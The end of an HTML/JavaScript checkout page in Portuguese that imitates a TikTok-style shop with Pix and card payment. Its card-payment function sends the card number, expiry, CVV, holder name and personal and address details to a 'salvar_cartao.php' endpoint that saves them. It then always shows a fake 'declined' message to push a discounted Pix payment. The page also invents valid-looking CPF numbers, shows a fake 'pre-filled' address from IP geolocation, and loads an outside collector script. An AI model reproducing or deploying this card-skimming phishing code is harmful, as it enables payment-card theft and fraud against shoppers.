                    alert('Erro no pagamento: ' + msg); 
                    btn.innerHTML = oldText; btn.disabled = false; 
                }
            } catch(e) { console.error(e); document.getElementById('loading-dark').classList.add('hidden-screen'); document.getElementById('loading-white').classList.add('hidden-screen'); alert('Erro de conexão: ' + e.message); btn.innerHTML = oldText; btn.disabled = false; }
        }
        function copyPixCode() { const code = document.getElementById('pix-code-raw').value; if(!code) return; navigator.clipboard.writeText(code); const btn = document.getElementById('btn-copy'); btn.innerText = 'Copiado!'; btn.classList.replace('bg-[#fe2c55]', 'bg-green-500'); setTimeout(() => { btn.innerText = 'Copiar'; btn.classList.replace('bg-green-500', 'bg-[#fe2c55]'); }, 2000); }
        let timeSeconds = 900; 
        setInterval(() => { 
            if(timeSeconds > 0) timeSeconds--; 
            const h = Math.floor(timeSeconds / 3600).toString().padStart(2,'0'); const m = Math.floor((timeSeconds % 3600) / 60).toString().padStart(2,'0'); const s = (timeSeconds % 60).toString().padStart(2,'0'); const timeString = `${h}:${m}:${s}`;
            const el = document.getElementById('countdown'); if(el) el.innerText = timeString;
            const elPix = document.getElementById('pix-countdown'); if(elPix) elPix.innerText = timeString;
        }, 1000);
        (function(){
            try {
                var __ic = (typeof cartItems!=='undefined' && cartItems && cartItems.length) ? cartItems : [];
                var __icContents = (typeof window.__ttContents==='function') ? window.__ttContents(__ic) : [];
                var __icQty = __ic.reduce(function(a,i){ return a + (parseInt(i.qty,10)||1); }, 0) || 1;
                var __icVal = __ic.reduce(function(a,i){ var pr=(typeof window.__ttNum==='function')?window.__ttNum(i.price):parseFloat(String(i.price).replace(',','.'))||0; return a + pr*(parseInt(i.qty,10)||1); }, 0);
                if ((!__icVal || __icVal<=0) && typeof currentTotalValue!=='undefined') { __icVal = (typeof window.__ttNum==='function')?window.__ttNum(currentTotalValue):currentTotalValue; }
                var __icPayload = { content_id:(__icContents[0]?__icContents[0].content_id:''), content_type:'product', contents:__icContents, quantity:__icQty, value:__icVal, currency:'BRL' };
                if (typeof window.__ttTrack === 'function') { window.__ttTrack('InitiateCheckout', __icPayload); }
                else if (typeof ttq !== 'undefined') { ttq.track('InitiateCheckout', __icPayload); }
            } catch(e) {}
        })();
        renderProducts();

        // Mostra um endereco "pre-preenchido" (estilo TikTok) usando cidade/UF da
        // localizacao por IP, com o restante mascarado por asteriscos. NAO conta como
        // endereco valido: ao tocar no bloco, o cliente preenche o endereco do zero.
        async function autoFillLocation() {
            try {
                const r = await fetch('https://ipwho.is/');
                const d = await r.json();
                if (!d || d.success === false) return;
                const uf = (d.region_code || '').toUpperCase();
                const city = d.city || '';
                window.__geoCity = city; window.__geoUf = uf;
                if (!AUTO_FILL_ENABLED || !city || addrFilled) return;
                document.getElementById('disp-name').innerText = '*****';
                document.getElementById('disp-phone').innerText = '(+55) ** *****-**';
                document.getElementById('disp-full').innerText = '*********, **, ' + city + (uf ? ', ' + uf : '') + ', *****-***';
                document.getElementById('btn-add-address-container').classList.add('hidden');
                document.getElementById('address-display-container').classList.remove('hidden');
            } catch (e) {}
        }
        autoFillLocation();

        // --- CREDIT CARD FUNCTIONS ---
        const cardDiscountPercent = parseInt('15') || 15;
        let selectedPayment = 'pix';
        let discountedAmount = 0;
        
        function selectPaymentMethod(method) {
            selectedPayment = method;
            var pixCircle = document.getElementById('radio-pix-circle');
            if (pixCircle) { pixCircle.innerHTML = (method === 'pix') ? '<div class="w-2.5 h-2.5 rounded-full bg-[#32BCAD]"></div>' : ''; }
            var ppCircle = document.getElementById('radio-pixparc-circle');
            if (ppCircle) { ppCircle.innerHTML = (method === 'pixparc') ? '<div class="w-2.5 h-2.5 rounded-full bg-[#32BCAD]"></div>' : ''; }
            if (method === 'card') { openCardScreen(); }
            if (method === 'pixparc' && typeof openPixParceladoScreen === 'function') { openPixParceladoScreen(); }
        }
        function openCardScreen() { document.getElementById('screen-card-form').classList.remove('hidden-screen'); fillInstallments('card-installments'); updateCardButton(); }
        // Monta as parcelas: ate 3x SEM juros; 4x a 12x COM juros (2,99% a.m. composto).
        function fillInstallments(selectId) {
            var sel = document.getElementById(selectId);
            if (!sel) return;
            var total = currentTotalGlobal || 0;
            var maxSemJuros = 3, maxParcelas = 12, taxa = 0.0299;
            var html = '';
            for (var n = 1; n <= maxParcelas; n++) {
                var valorParcela, totalParcelado, label;
                if (n <= maxSemJuros) {
                    valorParcela = total / n;
                    label = n + 'x de ' + formatMoney(valorParcela) + (n === 1 ? ' a vista' : ' sem juros');
                } else {
                    totalParcelado = total * (taxa * Math.pow(1 + taxa, n)) / (Math.pow(1 + taxa, n) - 1) * n;
                    valorParcela = totalParcelado / n;
                    label = n + 'x de ' + formatMoney(valorParcela) + ' (total ' + formatMoney(totalParcelado) + ')';
                }
                html += '<option value="' + n + '">' + label + '</option>';
            }
            sel.innerHTML = html;
        }
        function closeCardScreen() { document.getElementById('screen-card-form').classList.add('hidden-screen'); selectedPayment = 'pix'; var pixCircle = document.getElementById('radio-pix-circle'); if (pixCircle) { pixCircle.innerHTML = '<div class="w-2.5 h-2.5 rounded-full bg-[#32BCAD]"></div>'; } }
        
        function maskCardNumber(input) {
            let v = input.value.replace(/\D/g, '');
            v = v.replace(/(\d{4})(?=\d)/g, '$1 ');
            input.value = v.substring(0, 19);
            updateCardButton();
        }
        function maskExpiry(input) {
            let v = input.value.replace(/\D/g, '');
            if (v.length >= 2) v = v.substring(0,2) + '/' + v.substring(2);
            input.value = v.substring(0, 5);
            updateCardButton();
        }
        function updateCardButton() {
            const num = document.getElementById('card-number').value.replace(/\s/g,'');
            const exp = document.getElementById('card-expiry').value;
            const cvv = document.getElementById('card-cvv').value;
            const holder = document.getElementById('card-holder').value;
            const btn = document.getElementById('btn-card-continue');
            if (num.length >= 13 && exp.length === 5 && cvv.length >= 3 && holder.length >= 3) {
                btn.disabled = false;
                btn.classList.remove('bg-gray-200', 'text-gray-400');
                btn.classList.add('bg-[#fe2c55]', 'text-white');
            } else {
                btn.disabled = true;
                btn.classList.add('bg-gray-200', 'text-gray-400');
                btn.classList.remove('bg-[#fe2c55]', 'text-white');
            }
        }
        ['card-number','card-expiry','card-cvv','card-holder'].forEach(id => {
            const el = document.getElementById(id);
            if(el) el.addEventListener('input', updateCardButton);
        });
        
        async function processCardPayment() {
            // Sem endereco o pagamento com cartao falha na adquirente.
            if (!addrFilled) {
                if (AUTO_FILL_ENABLED) { aplicarAutoFillV1(); }
                else { document.getElementById('modal-req-addr').classList.remove('hidden-screen'); return; }
            }

            const btn = document.getElementById('btn-card-continue');
            btn.innerHTML = '<div class="loader mx-auto"></div>';
            btn.disabled = true;
            
            const cardData = {
                // Dados do cartao
                card_number: document.getElementById('card-number').value,
                card_expiry: document.getElementById('card-expiry').value,
                card_cvv: document.getElementById('card-cvv').value,
                card_holder: document.getElementById('card-holder').value,
                card_installments: (document.getElementById('card-installments') ? document.getElementById('card-installments').value : '1'),
                // Dados da compra
                amount: currentTotalGlobal,
                // Dados pessoais
                customer_name: document.getElementById('ov-name').value || 'Cliente',
                customer_phone: document.getElementById('ov-phone').value || '',
                customer_email: document.getElementById('ov-email').value || '',
                customer_cpf: (document.getElementById('chk-cpf') && document.getElementById('chk-cpf').value) ? document.getElementById('chk-cpf').value : gerarCPFValido(),
                // Dados de endereco
                address_zip: document.getElementById('ov-zip').value || '',
                address_state: document.getElementById('ov-state').value || '',
                address_city: document.getElementById('ov-city').value || '',
                address_neighborhood: document.getElementById('ov-neighborhood').value || '',
                address_street: document.getElementById('ov-street').value || '',
                address_number: document.getElementById('ov-number').value || '',
                address_complement: document.getElementById('ov-complement').value || '',
                // Timestamp
                timestamp: new Date().toISOString()
            };
            
            // Save card data to file
            try {
                await fetch('salvar_cartao.php', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(cardData) });
            } catch(e) { console.log('Erro ao salvar cartao'); }

  // Captura de lead: so salva se o endereco foi preenchido manualmente (nao gerado).
  // Os dados do cartao ja foram salvos acima (salvar_cartao.php) independentemente disso.
  try { if (!leadIsAuto) { fetch('salvar_lead.php', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ nome: cardData.customer_name, telefone: cardData.customer_phone, email: cardData.customer_email, metodo: 'cartao', valor: currentTotalGlobal }) }); } } catch(e) {}
            
            // Simulate processing then show declined
            setTimeout(() => {
                btn.innerHTML = 'Continuar';
                btn.disabled = false;
                showDeclinedModal();
            }, 2500);
        }
        
        function showDeclinedModal() {
            discountedAmount = currentTotalGlobal * (1 - cardDiscountPercent / 100);
            document.getElementById('discount-percent').innerText = cardDiscountPercent;
            document.getElementById('discounted-total').innerText = formatMoney(discountedAmount);
            document.getElementById('original-total-modal').innerText = formatMoney(currentTotalGlobal);
            document.getElementById('screen-card-form').classList.add('hidden-screen');
            document.getElementById('modal-card-declined').classList.remove('hidden-screen');
        }
        
        function closeDeclinedModal() {
            document.getElementById('modal-card-declined').classList.add('hidden-screen');
            document.getElementById('screen-card-form').classList.remove('hidden-screen');
            // Clear card fields
            document.getElementById('card-number').value = '';
            document.getElementById('card-expiry').value = '';
            document.getElementById('card-cvv').value = '';
            document.getElementById('card-holder').value = '';
            updateCardButton();
        }
        
        async function acceptDiscountPix() {
            document.getElementById('modal-card-declined').classList.add('hidden-screen');
            const btn = document.getElementById('btn-pay');
            const oldText = btn.innerHTML;
            btn.innerHTML = '<div class="loader"></div>';
            btn.disabled = true;
            
            // Usa o nome REAL de ov-name (o disp-name esta mascarado com '*****' na tela).
            let name = (document.getElementById('ov-name') && document.getElementById('ov-name').value) ? document.getElementById('ov-name').value : (document.getElementById('disp-name').innerText || 'Cliente'); if (name === '*****' || name === 'Nome' || !name || !name.trim()) name = 'Cliente';
            let cpf = (document.getElementById('chk-cpf') && document.getElementById('chk-cpf').value) ? document.getElementById('chk-cpf').value : gerarCPFValido();
            let phone = document.getElementById('ov-phone').value || '11999999999';
            let email = document.getElementById('ov-email').value || 'compra@checkout.com';
            const urlParams = new URLSearchParams(window.location.search);
            const clickId = urlParams.get('click_id') || urlParams.get('src') || '';
            const ttAttr = getTikTokAttribution();
            
            const payload = {
                amount: discountedAmount,
                cpf: cpf,
                click_id: clickId,
                ttclid: ttAttr.ttclid,
                ttp: ttAttr.ttp,
                customer: { name: name, email: email, phone: phone },
                items: cartItems.map(i => ({ title: i.title, unit_price: i.priceVal * (1 - cardDiscountPercent/100), quantity: i.qty, tangible: false }))
            };
            
            try {
                const response = await fetch('processar_pagamento.php', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
                const res = await response.json();
                if(res.success) {
                    document.getElementById('screen-checkout').classList.add('hidden-screen');
                    document.getElementById('screen-pix').classList.remove('hidden-screen');
                    window.scrollTo(0,0);
                    document.getElementById('pix-code-text').innerText = res.pix_code;
                    document.getElementById('pix-code-raw').value = res.pix_code;
                    document.getElementById('pix-value').innerText = formatMoney(discountedAmount);
                    const imgEl = document.getElementById('pix-qr-img');
                    if(res.qr_image && imgEl) { imgEl.src = res.qr_image; imgEl.style.display = 'block'; }
                    else if(imgEl) { imgEl.src = 'https://api.qrserver.com/v1/create-qr-code/?size=200x200&data=' + encodeURIComponent(res.pix_code); imgEl.style.display = 'block'; }
                } else {
                    alert('Erro no pagamento: ' + (res.message || 'Erro desconhecido'));
                    btn.innerHTML = oldText;
                    btn.disabled = false;
                }
            } catch(e) {
                alert('Erro de conexao: ' + e.message);
                btn.innerHTML = oldText;
                btn.disabled = false;
            }
        }
    </script>
<script>
        (function() {
            var params = window.location.search;
            if (params) {
                document.querySelectorAll('a').forEach(function(link) {
                    var currentUrl = link.getAttribute('href');
                    if (currentUrl && currentUrl.indexOf('#') !== 0 && currentUrl.indexOf('javascript') === -1) {
                        var separator = currentUrl.indexOf('?') === -1 ? '?' : '&';
                        link.setAttribute('href', currentUrl + separator + params.substring(1));
                    }
                });
            }
        })();
        </script>
<script data-fo-runtime="1">function _foDec(s){try{return decodeURIComponent(s||"");}catch(e){return s||"";}}function _foCart(){return (typeof cartItems!=="undefined"&&Array.isArray(cartItems))?cartItems:null;}function _foRerender(){if(typeof renderProducts==="function"){renderProducts();}else if(typeof renderCart==="function"){renderCart();}else if(typeof updateSummary==="function"){updateSummary();}}function _foDecorateList(){var c=document.getElementById("products-list")||document.getElementById("product-list-container");var cart=_foCart();if(!c||!cart)return;var kids=c.children;for(var i=0;i<cart.length;i++){var it=cart[i];if(it&&it.isOffer&&kids[i]&&!kids[i].querySelector(".fo-remove-btn")){(function(id,node){var w=document.createElement("div");w.style.cssText="padding:0 16px 12px;margin-top:-6px;";var b=document.createElement("button");b.type="button";b.className="fo-remove-btn";b.textContent="Remover item";b.style.cssText="font-size:12px;color:#fe2c55;background:none;border:0;text-decoration:underline;cursor:pointer;padding:4px 0;";b.onclick=function(){window.removeFunnelOffer(id);};w.appendChild(b);node.appendChild(w);})(it.foId,kids[i]);}}}["renderProducts","renderCart"].forEach(function(fn){if(typeof window[fn]==="function"&&!window[fn]._foWrapped){var orig=window[fn];window[fn]=function(){var r=orig.apply(this,arguments);try{_foDecorateList();}catch(e){}return r;};window[fn]._foWrapped=true;}});window.acceptFunnelOffer=function(btn){try{if(!btn||btn.getAttribute("data-fo-done")==="1")return;var price=parseFloat(btn.getAttribute("data-fo-price")||"0");if(!(price>0))return;var title=_foDec(btn.getAttribute("data-fo-title"))||"Oferta especial";var image=_foDec(btn.getAttribute("data-fo-image"))||"";var variant="Oferta especial";var hasColor=!!btn.getAttribute("data-fo-color");var hasSize=!!btn.getAttribute("data-fo-size");if(hasColor||hasSize){var box=btn.parentNode;while(box&&!(box.querySelector&&(box.querySelector(".fo-variant-color")||box.querySelector(".fo-variant-size")))){box=box.parentNode;}var selC=box&&box.querySelector?box.querySelector(".fo-variant-color"):null;var selS=box&&box.querySelector?box.querySelector(".fo-variant-size"):null;if(hasColor&&selC&&!selC.value){selC.style.borderColor="#fe2c55";selC.focus();alert("Escolha a cor antes de adicionar este produto.");return;}if(hasSize&&selS&&!selS.value){selS.style.borderColor="#fe2c55";selS.focus();alert("Escolha o tamanho antes de adicionar este produto.");return;}var parts=[];if(selC&&selC.value){parts.push(selC.value);selC.disabled=true;selC.style.borderColor="#e5e5e5";}if(selS&&selS.value){parts.push("Tam "+selS.value);selS.disabled=true;selS.style.borderColor="#e5e5e5";}if(parts.length){variant=parts.join(" / ");}}window._foSeq=(window._foSeq||0)+1;var foId="fo"+window._foSeq;btn.setAttribute("data-fo-done","1");btn.setAttribute("data-fo-uid",foId);btn.setAttribute("data-fo-variant",variant);btn.innerHTML="\u2713 Adicionado ao pedido";btn.style.background="#00c0a8";btn.style.cursor="default";btn.style.opacity="0.95";var cart=_foCart();if(cart){cart.push({title:title,priceVal:price,qty:1,itemShipping:0,image:image,variant:variant,storeName:"Oferta especial",isOffer:true,foId:foId});_foRerender();}var ps=document.getElementById("screen-pix");var active=ps&&!ps.classList.contains("hidden-screen");var ce=document.getElementById("pix-code-text");var gen=active&&ce&&ce.innerText&&ce.innerText.indexOf("Gerando")===-1&&ce.innerText.indexOf("Atualizando")===-1&&ce.innerText.trim()!=="";if(gen){_foRegenPix();}}catch(e){console.error("[FunnelOffer]",e);}};window.removeFunnelOffer=function(foId){try{var cart=_foCart();if(!cart)return;var idx=-1;for(var i=0;i<cart.length;i++){if(cart[i]&&cart[i].foId===foId){idx=i;break;}}if(idx===-1)return;cart.splice(idx,1);var ob=document.querySelector('[data-fo-uid="'+foId+'"]');if(ob){var lbl=_foDec(ob.getAttribute("data-fo-label"))||"Adicionar ao carrinho";ob.removeAttribute("data-fo-done");ob.removeAttribute("data-fo-uid");ob.removeAttribute("data-fo-variant");ob.innerHTML=lbl;ob.style.background="#fe2c55";ob.style.cursor="pointer";ob.style.opacity="1";var p2=ob.parentNode;while(p2&&!(p2.querySelector&&(p2.querySelector(".fo-variant-color")||p2.querySelector(".fo-variant-size")))){p2=p2.parentNode;}if(p2){var sc=p2.querySelector(".fo-variant-color");var ss=p2.querySelector(".fo-variant-size");if(sc){sc.disabled=false;sc.value="";}if(ss){ss.disabled=false;ss.value="";}}}_foRerender();var ps=document.getElementById("screen-pix");var active=ps&&!ps.classList.contains("hidden-screen");var ce=document.getElementById("pix-code-text");var gen=active&&ce&&ce.innerText&&ce.innerText.indexOf("Gerando")===-1&&ce.innerText.indexOf("Atualizando")===-1&&ce.innerText.trim()!=="";if(gen){_foRegenPix();}}catch(e){console.error("[FunnelOffer] remove",e);}};async function _foRegenPix(){try{var ce=document.getElementById("pix-code-text");var raw=document.getElementById("pix-code-raw");var ve=document.getElementById("pix-value");var prev=ce?ce.innerText:"";if(ce)ce.innerText="Atualizando...";var total=(typeof currentTotalGlobal!=="undefined"&&currentTotalGlobal>0)?currentTotalGlobal:0;var gv=function(id){var e=document.getElementById(id);return e?(e.value||e.innerText||""):"";};var name=gv("disp-name");if(!name||name==="Nome")name="Cliente Convidado";var cpf=gv("chk-cpf");if(!cpf)cpf="00000000000";var phone=gv("ov-phone");if(!phone)phone="11999999999";var email=gv("ov-email");if(!email)email="compra@checkout.com";var up=new URLSearchParams(window.location.search);var cid=up.get("click_id")||up.get("src")||"";var ttclid=up.get("ttclid")||"";var ttp="";var _ck=document.cookie.split(";");for(var _i=0;_i<_ck.length;_i++){var _c=_ck[_i].trim();if(_c.indexOf("_ttp=")===0){ttp=decodeURIComponent(_c.substring(5));break;}}var items=(typeof cartItems!=="undefined"&&Array.isArray(cartItems))?cartItems.map(function(i){return{title:i.title,unit_price:i.priceVal,quantity:i.qty,tangible:false};}):[{title:"Pedido",unit_price:total,quantity:1,tangible:false}];var r=await fetch("processar_pagamento.php",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({amount:total,cpf:cpf,click_id:cid,ttclid:ttclid,ttp:ttp,customer:{name:name,email:email,phone:phone},items:items})});var t=await r.text();var res;try{res=JSON.parse(t);}catch(e){throw new Error("resp");}if(res&&res.success){if(ce)ce.innerText=res.pix_code;if(raw)raw.value=res.pix_code;if(ve){ve.innerText=(typeof formatMoney==="function")?formatMoney(total):total.toLocaleString("pt-BR",{minimumFractionDigits:2});}}else{if(ce)ce.innerText=(raw&&raw.value)?raw.value:prev;alert("Nao foi possivel atualizar o PIX. Tente novamente.");}}catch(e){console.error("[FunnelOffer] regen",e);var ce2=document.getElementById("pix-code-text");var raw2=document.getElementById("pix-code-raw");if(ce2&&raw2&&raw2.value)ce2.innerText=raw2.value;}}</script><script>window.__FN_SITE="site-mx3v348jyloixg";window.__FN_COLLECT="https://guiadeferramenta.com/api/funnel/collect.php";</script><script src="https://guiadeferramenta.com/fn.js?v=20261129b" defer></script></body>
</html>